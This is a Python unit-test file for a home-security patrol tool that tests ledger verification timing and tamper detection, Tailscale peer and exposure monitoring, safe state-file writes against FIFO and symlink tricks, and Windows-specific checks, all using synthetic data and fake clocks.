                load_fn=lambda: next(loads))
        self.assertEqual(out["current_rows"], 10)
        self.assertEqual(out["pause_calls"], 3)
        self.assertEqual(out["wall"]["median_ms"], 3.0)
        self.assertEqual(out["wall"]["max_ms"], 43.0)
        self.assertEqual(out["cpu"]["median_ms"], 2.3)
        self.assertEqual(out["cpu"]["max_ms"], 2.3)
        self.assertEqual(out["off_cpu"]["max_ms"], 40.7)
        self.assertEqual(out["dominant_runs"]["cpu"], 3)
        self.assertEqual(out["dominant_runs"]["off_cpu"], 1)
        self.assertEqual(
            out["dominant_runs"]["off_cpu_at_least_80pct_wall"], 1)
        decomp = out["variance_decomposition"]
        self.assertGreater(decomp["off_cpu_variance_ratio"], 0.9)
        outlier = out["outliers"][0]
        self.assertEqual((outlier["count"], outlier["rounds"]),
                         (1, [2]))
        self.assertEqual(
            outlier["classes"]["off_cpu_dominated"], 1)
        self.assertEqual(out["findings_per_run"], [0])
        scaling = out["scaling"]
        self.assertTrue(scaling["synthetic"])
        self.assertEqual(
            [r["rows"] for r in scaling["sizes"]], [0, 10, 20])
        mean_fit = scaling["slope_breakdown_mean"]
        self.assertEqual(
            mean_fit["fits"]["wall"]["slope_ms_per_row"], 0.2)
        self.assertEqual(
            mean_fit["fits"]["cpu"]["slope_ms_per_row"], 0.15)
        self.assertEqual(
            mean_fit["fits"]["off_cpu"]["slope_ms_per_row"], 0.05)
        self.assertEqual(
            mean_fit["slope_sum_residual_ms_per_row"], 0.0)
        self.assertEqual(mean_fit["slope_shares"],
                         {"cpu": 0.75, "off_cpu": 0.25})
        self.assertEqual(
            scaling["sizes"][1]["median_us_per_row"]["wall"], 300.0)
        # パス等の生値は集計へ持ち込まない
        self.assertNotIn("ledger.jsonl",
                         json.dumps(out, ensure_ascii=False))

    def test_broken_ledger_and_bad_arguments(self):
        with tempfile.TemporaryDirectory() as tmp:
            ledger_path = os.path.join(tmp, "ledger.jsonl")
            with open(ledger_path, "w", encoding="utf-8") as handle:
                handle.write("{\"broken\": true}\n")
            with self.assertRaises(ValueError):
                orina_patrol.measure_ledger_verify_cpu_split(
                    1, ledger_path=ledger_path)
            empty_path = os.path.join(tmp, "empty.jsonl")
            open(empty_path, "w").close()
            for kwargs in (
                    {"repeats": 0}, {"repeats": True},
                    {"scaling_repeats": 0},
                    {"scaling_sizes": ()},
                    {"scaling_sizes": (10, 10)},
                    {"scaling_sizes": (-1,)},
                    {"thresholds_ms": (0.0,)},
                    {"thresholds_ms": (float("nan"),)},
                    {"check": 1}, {"between_rounds": 1}):
                repeats = kwargs.pop("repeats", 1)
                with self.assertRaises(ValueError):
                    orina_patrol.measure_ledger_verify_cpu_split(
                        repeats, ledger_path=empty_path, **kwargs)
            with self.assertRaises(ValueError):
                orina_patrol.measure_ledger_verify_cpu_split(1)
            # 実時計でも小さい合成台帳は測れる (既定の行数は
            # 現行0行のため0だけになり傾きは出ない)
            out = orina_patrol.measure_ledger_verify_cpu_split(
                2, ledger_path=empty_path, scaling_repeats=1)
            self.assertEqual(out["current_rows"], 0)
            self.assertIsNone(
                out["scaling"]["slope_breakdown_mean"]["fits"]["wall"])


class LedgerAppendCpuSplitTest(unittest.TestCase):
    def test_cpu_off_split_slope_and_fixed_cost(self):
        # 偽時計。壁 = 2 + 0.3ms/行 (固定費2msにfsync待ち含む想定)、
        # CPU = 0.5 + 0.2ms/行。平均傾きは壁0.3 = CPU0.2 + off0.1、
        # 切片も壁2.0 = CPU0.5 + off1.5 に厳密に割れるはず
        now = {"wall": 0.0, "cpu": 0.0}
        seen = []

        def fake_append(path):
            name = os.path.basename(path)
            rows = int(name[len("work-"):-len(".jsonl")])
            seen.append(rows)
            now["wall"] += (2.0 + 0.3 * rows) / 1000
            now["cpu"] += (0.5 + 0.2 * rows) / 1000

        loads = iter([(2.0, 0.0, 0.0), (3.0, 0.0, 0.0)])
        pauses = []
        out = orina_patrol.measure_ledger_append_cpu_split(
            sizes=(0, 10, 20), repeats=2, append_one=fake_append,
            wall_clock=lambda: now["wall"],
            cpu_clock=lambda: now["cpu"],
            between_rounds=lambda: pauses.append(1),
            load_fn=lambda: next(loads))
        self.assertTrue(out["synthetic"])
        self.assertEqual(out["pause_calls"], 1)
        # 順序回転: 1回目 0,10,20 / 2回目 10,20,0
        self.assertEqual(seen, [0, 10, 20, 10, 20, 0])
        fixed = out["fixed_cost_zero_rows"]
        self.assertEqual(fixed["wall_median_ms"], 2.0)
        self.assertEqual(fixed["cpu_median_ms"], 0.5)
        self.assertEqual(fixed["off_cpu_median_ms"], 1.5)
        self.assertEqual(fixed["off_cpu_share_of_wall_total"], 0.75)
        mean_fit = out["slope_breakdown_mean"]
        self.assertEqual(
            mean_fit["fits"]["wall"]["slope_ms_per_row"], 0.3)
        self.assertEqual(
            mean_fit["fits"]["cpu"]["slope_ms_per_row"], 0.2)
        self.assertEqual(
            mean_fit["fits"]["off_cpu"]["slope_ms_per_row"], 0.1)
        self.assertEqual(
            mean_fit["slope_sum_residual_ms_per_row"], 0.0)
        self.assertEqual(mean_fit["intercept_sum_residual_ms"], 0.0)
        self.assertEqual(mean_fit["fits"]["wall"]["intercept_ms"], 2.0)
        self.assertEqual(mean_fit["slope_shares"],
                         {"cpu": 0.667, "off_cpu": 0.333})
        self.assertEqual(
            out["sizes"][2]["dominant_runs"]["cpu"], 2)
        self.assertEqual(
            out["sizes"][2]["median_us_per_row"]["cpu"], 225.0)
        self.assertNotIn("work-", json.dumps(out, ensure_ascii=False))

    def test_real_append_and_bad_arguments(self):
        # 実時計・実appendでも小さい合成台帳は測れ、追記後検証を通る
        out = orina_patrol.measure_ledger_append_cpu_split(
            sizes=(0, 5), repeats=2)
        self.assertEqual([r["rows"] for r in out["sizes"]], [0, 5])
        self.assertEqual(out["sizes"][0]["errors"], {})
        self.assertIsNotNone(out["fixed_cost_zero_rows"])
        for kwargs in ({"sizes": ()}, {"sizes": (5, 5)},
                       {"sizes": (-1,)}, {"sizes": (True,)},
                       {"repeats": 0}, {"repeats": True},
                       {"append_one": 1}, {"between_rounds": 1}):
            with self.assertRaises(ValueError):
                orina_patrol.measure_ledger_append_cpu_split(**kwargs)


class LedgerVerifyBreakdownTest(unittest.TestCase):
    def test_initial_read_uses_no_block_helper(self):
        # 合成台帳の初期読みが FIFO・デバイス差し替えで固まらない
        # 読み方を通ること (ヘルパーが止めたら測定も止まる)
        with mock.patch.object(
                orina_patrol, "_read_bytes_no_block",
                side_effect=ValueError("通常ファイルでない")):
            with self.assertRaises(ValueError):
                orina_patrol.measure_ledger_verify_breakdown(
                    rows=3, repeats=1)

    def test_read_split_uses_no_block_helper(self):
        # 工程計測の read_split も初期読みと同じ止まらない
        # 読み方を通ること (between_rounds の間に FIFO へ
        # 差し替えられても書き手待ちで固まらない)。
        # 初期読み1回 + repeats 回の read_split で呼ばれる
        original = orina_patrol._read_bytes_no_block
        calls = []

        def counting(path):
            calls.append(path)
            return original(path)

        with mock.patch.object(
                orina_patrol, "_read_bytes_no_block", counting):
            out = orina_patrol.measure_ledger_verify_breakdown(
                rows=3, repeats=2)
        self.assertEqual(out["rows"], 3)
        self.assertEqual(len(calls), 3)

    def test_phase_shares_and_residual(self):
        # 偽CPU時計は呼ぶたび1ms進むため、各工程も全体も
        # 中央値1ms、工程合計6ms、residual -5ms になるはず
        ticks = {"cpu": 0.0}

        def fake_cpu():
            ticks["cpu"] += 0.001
            return ticks["cpu"]

        loads = iter([(2.0, 0.0, 0.0), (3.0, 0.0, 0.0)])
        pauses = []
        out = orina_patrol.measure_ledger_verify_breakdown(
            rows=12, repeats=3, cpu_clock=fake_cpu,
            between_rounds=lambda: pauses.append(1),
            load_fn=lambda: next(loads))
        self.assertTrue(out["synthetic"])
        self.assertEqual(out["rows"], 12)
        self.assertEqual(out["pause_calls"], 2)
        self.assertEqual(
            set(out["phases"]),
            {"read_split", "json_parse", "hash_recompute",
             "shape_check", "redump_compare", "ts_chain"})
        for phase in out["phases"].values():
            self.assertEqual(phase["cpu"]["median_ms"], 1.0)
            self.assertEqual(phase["share_of_phase_sum"], 0.167)
            self.assertEqual(phase["share_of_full_verify"], 1.0)
        self.assertEqual(out["phase_sum_median_cpu_ms"], 6.0)
        self.assertEqual(
            out["full_verify"]["cpu"]["median_ms"], 1.0)
        self.assertEqual(out["residual_median_cpu_ms"], -5.0)
        self.assertIn(out["dominant_phase"], out["phases"])
        self.assertNotIn("synthetic.jsonl",
                         json.dumps(out, ensure_ascii=False))

    def test_real_small_and_bad_arguments(self):
        out = orina_patrol.measure_ledger_verify_breakdown(
            rows=20, repeats=2)
        self.assertEqual(out["rows"], 20)
        self.assertGreater(out["bytes_per_row"], 0)
        shares = [p["share_of_phase_sum"]
                  for p in out["phases"].values()]
        self.assertAlmostEqual(sum(shares), 1.0, places=2)
        for kwargs in ({"rows": 0}, {"rows": True},
                       {"rows": 1.5}, {"repeats": 0},
                       {"repeats": True},
                       {"between_rounds": 1}):
            with self.assertRaises(ValueError):
                orina_patrol.measure_ledger_verify_breakdown(
                    **kwargs)


class LedgerIncrementalVerifyTest(unittest.TestCase):
    def test_tamper_scope_and_fake_clock_ratio(self):
        # 偽CPU時計は呼ぶたび1ms進むため、全行も増分も中央値
        # 1msで比1.0・高速化1.0倍になるはず
        ticks = {"cpu": 0.0}

        def fake_cpu():
            ticks["cpu"] += 0.001
            return ticks["cpu"]

        loads = iter([(2.0, 0.0, 0.0), (3.0, 0.0, 0.0)])
        pauses = []
        out = orina_patrol.measure_ledger_incremental_verify(
            rows=12, tail_sizes=(0, 3, 6), repeats=3,
            cpu_clock=fake_cpu,
            between_rounds=lambda: pauses.append(1),
            load_fn=lambda: next(loads))
        self.assertTrue(out["synthetic"])
        self.assertEqual(out["pause_calls"], 2)
        for tail in out["tails"]:
            self.assertEqual(tail["cpu"]["median_ms"], 1.0)
            self.assertEqual(tail["median_cpu_ratio_vs_full"], 1.0)
            self.assertEqual(tail["speedup_vs_full"], 1.0)
        self.assertIsNone(
            out["tails"][0]["median_cpu_us_per_tail_row"])
        tamper = out["tamper"]
        self.assertEqual(tamper["checkpoint_rows"], 6)
        self.assertEqual(len(tamper["cases"]), 14)
        # 連鎖を壊したままの前半・チェックポイント行改変だけが
        # 全行で拾えて増分で見逃す範囲
        self.assertEqual(
            tamper["incremental_missed_but_full_detected"],
            ["pre-value", "pre-value-rehash-single",
             "checkpoint-row-value",
             "checkpoint-row-rehash-single"])
        # 末尾の作り直しとチェックポイント時点への切り戻しは
        # 署名のないチェーンではどちらでも見えない
        self.assertEqual(
            tamper["both_missed"],
            ["tail-rewrite-rehash-chain",
             "truncate-to-checkpoint"])
        # 前半の連鎖再計算は head アンカーで、チェックポイント
        # より短い切り捨ては byte_offset で増分側だけが拾う
        self.assertEqual(
            tamper["incremental_only_detected"],
            ["pre-rewrite-rehash-chain",
             "truncate-below-checkpoint"])
        self.assertEqual(tamper["full_detected"], 10)
        self.assertEqual(tamper["incremental_detected"], 8)
        self.assertNotIn("synthetic.jsonl",
                         json.dumps(out, ensure_ascii=False))
        self.assertNotIn("tampered",
                         json.dumps(out, ensure_ascii=False))

    def test_real_small_and_bad_arguments(self):
        out = orina_patrol.measure_ledger_incremental_verify(
            rows=60, tail_sizes=(0, 10), repeats=2)
        self.assertEqual(
            [t["tail_rows"] for t in out["tails"]], [0, 10])
        # 末尾10行の増分は全行60行よりCPUが小さいはず
        self.assertLess(
            out["tails"][1]["cpu"]["median_ms"],
            out["full_verify"]["cpu"]["median_ms"])
        for kwargs in ({"rows": 7}, {"rows": True},
                       {"tail_sizes": ()},
                       {"tail_sizes": (5, 5)},
                       {"tail_sizes": (-1,)},
                       {"tail_sizes": (2000,)},
                       {"repeats": 0}, {"repeats": True},
                       {"between_rounds": 1}):
            with self.assertRaises(ValueError):
                orina_patrol.measure_ledger_incremental_verify(
                    **kwargs)

    def test_tail_fifo_broken_link_and_oversize_do_not_block(self):
        # 台帳が FIFO へ差し替えられると素の open は書き手待ちで
        # 戻らない。壊れたリンクは生の例外、巨大な末尾は丸読み
        # になるため、どれも即 ok=False で止まること
        checkpoint = {"rows": 0, "head_hash": "genesis:empty",
                      "byte_offset": 0, "last_ts": None}
        with tempfile.TemporaryDirectory() as tmp:
            fifo = os.path.join(tmp, "fifo.jsonl")
            os.mkfifo(fifo)
            got = orina_patrol._verify_ledger_tail(fifo, checkpoint)
            self.assertFalse(got["ok"])
            self.assertEqual(got["reason_class"], "not-regular-file")

            broken = os.path.join(tmp, "broken.jsonl")
            os.symlink(os.path.join(tmp, "missing"), broken)
            got = orina_patrol._verify_ledger_tail(
                broken, checkpoint)
            self.assertFalse(got["ok"])
            self.assertEqual(got["reason_class"], "unreadable-ledger")

            big = os.path.join(tmp, "big.jsonl")
            with open(big, "wb") as handle:
                handle.truncate(
                    orina_patrol._MAX_LEDGER_TAIL_BYTES + 1)
            got = orina_patrol._verify_ledger_tail(big, checkpoint)
            self.assertFalse(got["ok"])
            self.assertEqual(got["reason_class"], "tail-too-large")

            empty = os.path.join(tmp, "empty.jsonl")
            pathlib.Path(empty).touch()
            got = orina_patrol._verify_ledger_tail(
                empty, checkpoint)
            self.assertTrue(got["ok"])
            self.assertEqual(got["tail_rows"], 0)


class TailnetPlainFallbackTest(unittest.TestCase):
    """--json が使えないクライアントの表示形式を読む経路。

    合成データのみ。実環境では終了コード2で表示形式へ落ち、
    ピア4台を読めることを件数だけで確かめた (識別子は残さない)。
    """

    def plain(self, *names):
        lines = [
            "Connected", "", "Tailnet access:",
            "  案内文 (合成)", "",
            "login server: https://example.invalid",
            "100.64.0.1", "fd7a:115c:a1e0::1",
        ]
        for i, name in enumerate(names, start=2):
            lines.append(
                f"{name}\t100.64.0.{i}, fd7a:115c:a1e0::{i:x}")
        return "\n".join(lines) + "\n"

    def run_plain(self, text, json_code=2, plain_code=0):
        calls = []

        def run(cmd, timeout=30):
            calls.append(cmd)
            if cmd == ["tailscale", "status", "--json"]:
                return json_code, ""
            self.assertEqual(cmd, ["tailscale", "status"])
            return plain_code, text
        run.calls = calls
        return run

    def test_plain_fallback_baseline_change_and_accept(self):
        with tempfile.TemporaryDirectory() as tmp:
            state = os.path.join(tmp, "tailnet.json")
            run = self.run_plain(self.plain("peer-a", "peer-b"))
            self.assertEqual(
                orina_patrol.check_tailnet(state, run=run), [])
            self.assertEqual(run.calls, [
                ["tailscale", "status", "--json"],
                ["tailscale", "status"]])
            with open(state, encoding="utf-8") as f:
                saved = f.read()
            payload = json.loads(saved)
            self.assertEqual(payload["version"], 3)
            self.assertEqual(payload["source"], "plain")
            # 到達範囲は表示形式で観測できない。0件と偽らない
            self.assertIsNone(payload["exposure"])
            self.assertEqual(len(payload["peer_hashes"]), 2)
            self.assertEqual(os.stat(state).st_mode & 0o777, 0o600)
            for raw in ("peer-a", "peer-b", "100.64", "example"):
                self.assertNotIn(raw, saved)
            self.assertEqual(orina_patrol.check_tailnet(
                state, run=self.run_plain(
                    self.plain("peer-a", "peer-b"))), [])
            changed = self.run_plain(self.plain("peer-a", "peer-c"))
            for _ in range(2):  # 受け入れるまで毎回出る
                findings = orina_patrol.check_tailnet(
                    state, run=changed)
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-TAILNET-NEW", "R-ORINA-TAILNET-GONE"])
                self.assertEqual([f.count for f in findings], [1, 1])
                blob = "".join(f.summary + f.proposal
                               for f in findings)
                self.assertNotIn("peer-c", blob)
            orina_patrol.check_tailnet(
                state, run=changed, accept_changes=True)
            self.assertEqual(orina_patrol.check_tailnet(
                state, run=self.run_plain(
                    self.plain("peer-a", "peer-c"))), [])

    def test_plain_bad_shape_and_both_fail_are_unknown(self):
        good = self.plain("peer-a")
        for bad in (
                good.replace("Connected", "Disconnected", 1),
                good.replace("login server:", "server:"),
                good.replace("\t100.64.0.2", " 100.64.0.2"),
                good.replace("100.64.0.2", "not-an-address"),
                self.plain("peer-a", "peer-a"),
                good + "advertised-route-line\n",
                "Connected\n"):
            self.assertIsNone(
                orina_patrol.parse_tailnet_plain_peers(bad), bad)
        with tempfile.TemporaryDirectory() as tmp:
            state = os.path.join(tmp, "tailnet.json")
            findings = orina_patrol.check_tailnet(
                state, run=self.run_plain("", plain_code=1))
            self.assertEqual(findings[0].rule_id,
                             "R-ORINA-TAILNET-UNKNOWN")
            self.assertFalse(os.path.exists(state))

    def test_source_switch_is_not_reported_as_membership_change(self):
        # JSONで作ったベースラインをplainの名前ハッシュと比べると
        # 全端末が新規・消滅に見えるため、形式切替は確認不能にし、
        # 受け入れで初めて新しい形式のベースラインへ移す
        json_text = json.dumps({
            "BackendState": "Running", "Self": {"ID": "self-id"},
            "Peer": {"k": {"ID": "alpha"}}})

        def run_json(cmd, timeout=30):
            self.assertEqual(cmd, ["tailscale", "status", "--json"])
            return 0, json_text

        with tempfile.TemporaryDirectory() as tmp:
            state = os.path.join(tmp, "tailnet.json")
            self.assertEqual(orina_patrol.check_tailnet(
                state, run=run_json), [])
            plain_run = self.run_plain(self.plain("peer-a"))
            findings = orina_patrol.check_tailnet(
                state, run=plain_run)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-TAILNET-UNKNOWN"])
            self.assertIn("読み取り形式が変わった",
                          findings[0].summary)
            with open(state, encoding="utf-8") as f:
                self.assertEqual(json.load(f)["source"], "json")
            findings = orina_patrol.check_tailnet(
                state, run=plain_run, accept_changes=True)
            self.assertEqual(len(findings), 1)
            with open(state, encoding="utf-8") as f:
                self.assertEqual(json.load(f)["source"], "plain")
            self.assertEqual(orina_patrol.check_tailnet(
                state, run=self.run_plain(self.plain("peer-a"))), [])

    def test_state_write_fsyncs_parent_dir_after_replace(self):
        # 本体の fsync と os.replace だけでは差し替えの登録が
        # 停電・クラッシュで旧状態へ戻り、受け入れ済みの
        # 接続元が再通知されたり変化を見逃したりしうる。
        # 親ディレクトリも fsync してから保存完了とし、その
        # 固定に失敗したら成功にしないことを合成で確かめる。
        hashes = {"a" * 64}
        with tempfile.TemporaryDirectory() as tmp:
            state = os.path.join(tmp, "tailnet.json")
            events = []
            real_fsync = os.fsync
            real_replace = os.replace

            def recording_fsync(fd):
                kind = ("dir" if stat.S_ISDIR(os.fstat(fd).st_mode)
                        else "file")
                events.append(f"fsync:{kind}")
                return real_fsync(fd)

            def recording_replace(src, dst):
                events.append("replace")
                return real_replace(src, dst)

            with mock.patch.object(orina_patrol.os, "fsync",
                                   recording_fsync), \
                    mock.patch.object(orina_patrol.os, "replace",
                                      recording_replace):
                self.assertTrue(orina_patrol._write_tailnet_state(
                    state, hashes, None, "plain"))
            self.assertEqual(events,
                             ["fsync:file", "replace", "fsync:dir"])

            def failing_dir_fsync(fd):
                if stat.S_ISDIR(os.fstat(fd).st_mode):
                    raise OSError("synthetic")
                return real_fsync(fd)

            with mock.patch.object(orina_patrol.os, "fsync",
                                   failing_dir_fsync):
                self.assertFalse(orina_patrol._write_tailnet_state(
                    state, {"b" * 64}, None, "plain"))
            # 差し替え済みの新しい状態は戻らず、tmp も残らない
            loaded, _, status, _ = orina_patrol._load_tailnet_state(
                state)
            self.assertEqual((loaded, status), ({"b" * 64}, "ok"))
            self.assertFalse(os.path.exists(state + ".tmp"))

    def test_state_write_tmp_symlink_does_not_overwrite(self):
        # 固定名 tmp (保存先 + ".tmp") へ先置きされた symlink を
        # 辿ると、台帳等の別ファイルが状態JSONで上書きされ、
        # os.replace で状態ファイル自体が symlink に化けていた。
        # 推測できない名の排他作成では先置きに触れず保存できる。
        with tempfile.TemporaryDirectory() as tmp:
            state = os.path.join(tmp, "tailnet.json")
            victim = os.path.join(tmp, "victim.txt")
            with open(victim, "w", encoding="utf-8") as f:
                f.write("keep")
            os.symlink(victim, state + ".tmp")
            self.assertTrue(orina_patrol._write_tailnet_state(
                state, {"a" * 64}, None, "plain"))
            with open(victim, encoding="utf-8") as f:
                self.assertEqual(f.read(), "keep")
            self.assertFalse(os.path.islink(state))
            loaded, _, status, _ = orina_patrol._load_tailnet_state(
                state)
            self.assertEqual((loaded, status), ({"a" * 64}, "ok"))

    def test_state_load_fifo_and_broken_link_are_corrupt(self):
        # 素の open は FIFO で書き手待ちになり巡回が止まる。
        # 壊れたリンクは missing に化けると、変化を比べずに
        # 現在の構成を新しいベースラインとして黙って受け入れる。
        # どちらも corrupt (確認不能) として即座に返ること。
        with tempfile.TemporaryDirectory() as tmp:
            state = os.path.join(tmp, "tailnet.json")
            self.assertEqual(
                orina_patrol._load_tailnet_state(state)[2],
                "missing")
            if hasattr(os, "mkfifo"):
                os.mkfifo(state)
                self.assertEqual(
                    orina_patrol._load_tailnet_state(state),
                    (None, None, "corrupt", ""))
                os.unlink(state)
            os.symlink(os.path.join(tmp, "gone.json"), state)
            self.assertEqual(
                orina_patrol._load_tailnet_state(state),
                (None, None, "corrupt", ""))


class TailnetExposureTest(unittest.TestCase):
    def status(self, peers, self_node=None):
        return json.dumps({
            "BackendState": "Running",
            "Self": self_node or {"ID": "self-id"},
            "Peer": {f"nodekey:{p['ID']}": p for p in peers}})

    def run_with(self, text):
        def run(cmd, timeout=30):
            self.assertEqual(cmd, ["tailscale", "status", "--json"])
            return 0, text
        return run

    def test_exposure_change_persists_until_accepted(self):
        base = self.status([{"ID": "alpha", "HostName": "host-a"}])
        widened = self.status([
            {"ID": "alpha", "HostName": "host-a",
             "ShareeNode": True, "ExitNodeOption": True,
             "PrimaryRoutes": ["192.168.10.0/24"]},
            {"ID": "beta", "ExitNode": True}])
        # beta は新規端末でもある。分類と件数だけが出て、
        # ホスト名・経路・生の識別子は所見にも状態にも残らない
        with tempfile.TemporaryDirectory() as tmp:
            state = os.path.join(tmp, "tailnet.json")
            self.assertEqual(orina_patrol.check_tailnet(
                state, run=self.run_with(base)), [])
            for _ in range(2):
                findings = orina_patrol.check_tailnet(
                    state, run=self.run_with(widened))
                self.assertEqual(
                    [f.rule_id for f in findings],
                    ["R-ORINA-TAILNET-NEW",
                     "R-ORINA-TAILNET-EXPOSURE"])
                exposure = findings[1]
                self.assertEqual(exposure.verdict, "boundary")
                self.assertEqual(exposure.count, 4)
                for label in ("共有端末", "出口ノード候補",
                              "使用中の出口ノード", "サブネット経路"):
                    self.assertIn(label, exposure.summary)
                blob = "".join(f.summary + f.proposal
                               for f in findings)
                for raw in ("alpha", "beta", "host-a", "192.168"):
                    self.assertNotIn(raw, blob)
            orina_patrol.check_tailnet(
                state, run=self.run_with(widened), accept_changes=True)
            self.assertEqual(orina_patrol.check_tailnet(
                state, run=self.run_with(widened)), [])
            with open(state, encoding="utf-8") as f:
                saved = f.read()
            self.assertEqual(json.loads(saved)["version"], 3)
            self.assertEqual(json.loads(saved)["source"], "json")
            for raw in ("alpha", "beta", "192.168"):
                self.assertNotIn(raw, saved)

    def test_v1_state_asks_before_accepting_exposure(self):
        # 旧形式 (端末だけ) では現在の到達範囲を黙って受け入れず、
        # 確認の所見を出してから受け入れる
        text = self.status([{"ID": "alpha", "ShareeNode": True}])
        with tempfile.TemporaryDirectory() as tmp:
            state = os.path.join(tmp, "tailnet.json")
            hashes = orina_patrol.parse_tailnet_peers(text)
            with open(state, "w", encoding="utf-8") as f:
                json.dump({"version": 1,
                           "peer_hashes": sorted(hashes)}, f)
            findings = orina_patrol.check_tailnet(
                state, run=self.run_with(text))
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-TAILNET-EXPOSURE"])
            self.assertIn("共有端末1件", findings[0].summary)
            orina_patrol.check_tailnet(
                state, run=self.run_with(text), accept_changes=True)
            self.assertEqual(orina_patrol.check_tailnet(
                state, run=self.run_with(text)), [])

    def test_bad_exposure_shape_is_unknown_not_empty(self):
        for peer in ({"ID": "alpha", "ShareeNode": "yes"},
                     {"ID": "alpha", "PrimaryRoutes": "192.168.0.0/16"},
                     {"ID": "alpha", "PrimaryRoutes": [123]}):
            text = self.status([peer])
            self.assertIsNone(
                orina_patrol.parse_tailnet_exposure(text))
            with tempfile.TemporaryDirectory() as tmp:
                state = os.path.join(tmp, "tailnet.json")
                findings = orina_patrol.check_tailnet(
                    state, run=self.run_with(text))
                self.assertEqual(findings[0].rule_id,
                                 "R-ORINA-TAILNET-UNKNOWN")
                self.assertFalse(os.path.exists(state))
        # 自機のサブネット広告も到達範囲に入る
        exposure = orina_patrol.parse_tailnet_exposure(self.status(
            [], self_node={"ID": "self-id",
                           "PrimaryRoutes": ["10.0.0.0/24"]}))
        self.assertEqual(len(exposure["subnet_router"]), 1)
        self.assertNotIn("10.0.0.0", str(exposure))



class JstDateBasisTest(unittest.TestCase):
    def test_default_as_of_uses_later_of_jst_and_device_date(self):
        utc = datetime.timezone.utc
        self.assertEqual(
            orina_patrol._today_date(
                datetime.datetime(2026, 12, 11, 15, 30, tzinfo=utc)),
            datetime.date(2026, 12, 12))

        # UTC+14では現地2026-12-12 01:00でもJSTは12-11 20:00。
        # 現地当日の日付入力を未来扱いにしない。
        plus14 = datetime.timezone(datetime.timedelta(hours=14))
        self.assertEqual(
            orina_patrol._today_date(datetime.datetime(
                2026, 12, 12, 1, 0, tzinfo=plus14)),
            datetime.date(2026, 12, 12))
        # JST基準91日はstale (UTC前日基準の90日では出ない境界)
        data = {"schema_version": 1, "entries": [{
            "entry_id": "mail-password", "kind": "password",
            "purpose": "mail", "scope": "account_wide",
            "revoke_step": "rotate_password", "priority": 1,
            "status": "active", "last_reviewed": "2026-09-12",
            "depends_on": []}]}
        with tempfile.TemporaryDirectory() as tmp:
            path = os.path.join(tmp, "inv.json")
            with open(path, "w") as f:
                json.dump(data, f)
            with mock.patch.object(
                    orina_patrol, "_today_date",
                    return_value=datetime.date(2026, 12, 12)):
                findings = orina_patrol.check_revocation_inventory(path)
            self.assertEqual([f.rule_id for f in findings],
                             ["R-ORINA-REVOCATION-STALE"])

class RunDecodingTest(unittest.TestCase):
    def test_invalid_output_bytes_do_not_crash_patrol(self):
        # コマンド出力にUTF-8として壊れたバイトが混ざっても
        # UnicodeDecodeErrorで巡回全体を落とさず、置換して読む
        import sys
        code, out = orina_patrol._run(
            [sys.executable, "-c",
             "import sys; sys.stdout.buffer.write(b'\\xff ok')"])
        self.assertEqual(code, 0)
        self.assertIn("ok", out)

    def test_oversized_output_is_unknown_not_kept(self):
        # capture_output のままだと膨れた出力が全部メモリへ入り、
        # 一部だけ読めば「異常なし」に誤読する。上限超過は
        # 非0コード・空出力で「確認できなかった」側へ倒す。
        # 通常出力と無いコマンドの扱いは変えない
        import sys
        code, out = orina_patrol._run(
            [sys.executable, "-c",
             "import sys; sys.stdout.write('x' * 9000000)"])
        self.assertEqual((code, out), (125, ""))
        self.assertEqual(
            orina_patrol._run(
                [sys.executable, "-c", "print('ok')"]),
            (0, "ok\n"))
        self.assertEqual(
            orina_patrol._run(["/nonexistent-orina-cmd"]),
            (127, ""))


class WindowsStandalonePatrolTest(unittest.TestCase):
    def test_windows_patrol_uses_netstat_and_windows_update(self):
        # Windows単体には ss/apt が無く、Linux向けステップのままでは
        # 正常でも毎回「確認できなかった」所見になる。netstat・
        # ProgramData の sshd_config・ローカル Windows Update へ寄せる
        netstat = ("  TCP    127.0.0.1:8642  0.0.0.0:0  LISTENING  11\n"
                   "  TCP    0.0.0.0:22  0.0.0.0:0  LISTENING  22\n"
                   "  TCP    [::]:445  [::]:0  LISTENING  33\n"
                   "  UDP    0.0.0.0:5353  *:*  44\n")
        seen_cmds = []

        def fake_run(cmd, timeout=30):
            seen_cmds.append(cmd)
            if cmd[0] == "netstat":
                return 0, netstat
            return 0, "PENDING=3\nREBOOT=1\n"

        listening = orina_patrol.check_listening(
            run=fake_run, platform_name="nt")
        self.assertEqual([f.rule_id for f in listening],
                         ["R-ORINA-PUBLIC-PORT"])
        # TCP 2件に加えUDP 5353も公開待ち受けとして数える
        self.assertEqual(listening[0].count, 3)

        seen_paths = []
        self.assertEqual(orina_patrol.check_local_sshd(
            read=lambda path: seen_paths.append(path)
            or "PasswordAuthentication no", platform_name="nt"), [])
        self.assertEqual(seen_paths,
                         [r"C:\ProgramData\ssh\sshd_config"])

        updates = orina_patrol.check_local_windows_updates(run=fake_run)
        self.assertEqual([(f.rule_id, f.subject, f.count)
                          for f in updates],
                         [("R-ORINA-UPDATES-PENDING", "local:update", 3),
                          ("R-ORINA-REBOOT-REQUIRED", "local:reboot", 1)])
        self.assertEqual(seen_cmds[-1][:3],
                         ["powershell", "-NoProfile", "-NonInteractive"])
        unknown = orina_patrol.check_local_windows_updates(
            run=lambda cmd, timeout=30: (127, ""))
        self.assertEqual([(f.rule_id, f.cause) for f in unknown],
                         [("R-ORINA-UPDATE-UNKNOWN", "command-failed")])

        # 巡回のステップ構成も Windows では apt-updates でなく
        # windows-updates になる
        quiet = mock.Mock(return_value=[])
        with tempfile.TemporaryDirectory() as tmp, \
                mock.patch.multiple(
                    orina_patrol, check_listening=quiet,
                    check_local_sshd=quiet,
                    check_local_windows_updates=quiet,
                    check_apt_updates=mock.Mock(
                        side_effect=AssertionError("apt must not run")),
                    check_ledger=quiet, check_baseline=quiet):
            result = orina_patrol.patrol(
                ledger_path=os.path.join(tmp, "ledger.jsonl"),
                baseline_path=os.path.join(tmp, "base.json"),
                check_secrets=False, record=False, platform_name="nt")
        steps = [row["step"] for row in result["timing"]["steps"]]
        self.assertIn("windows-updates", steps)
        self.assertNotIn("apt-updates", steps)


if __name__ == "__main__":
    unittest.main()
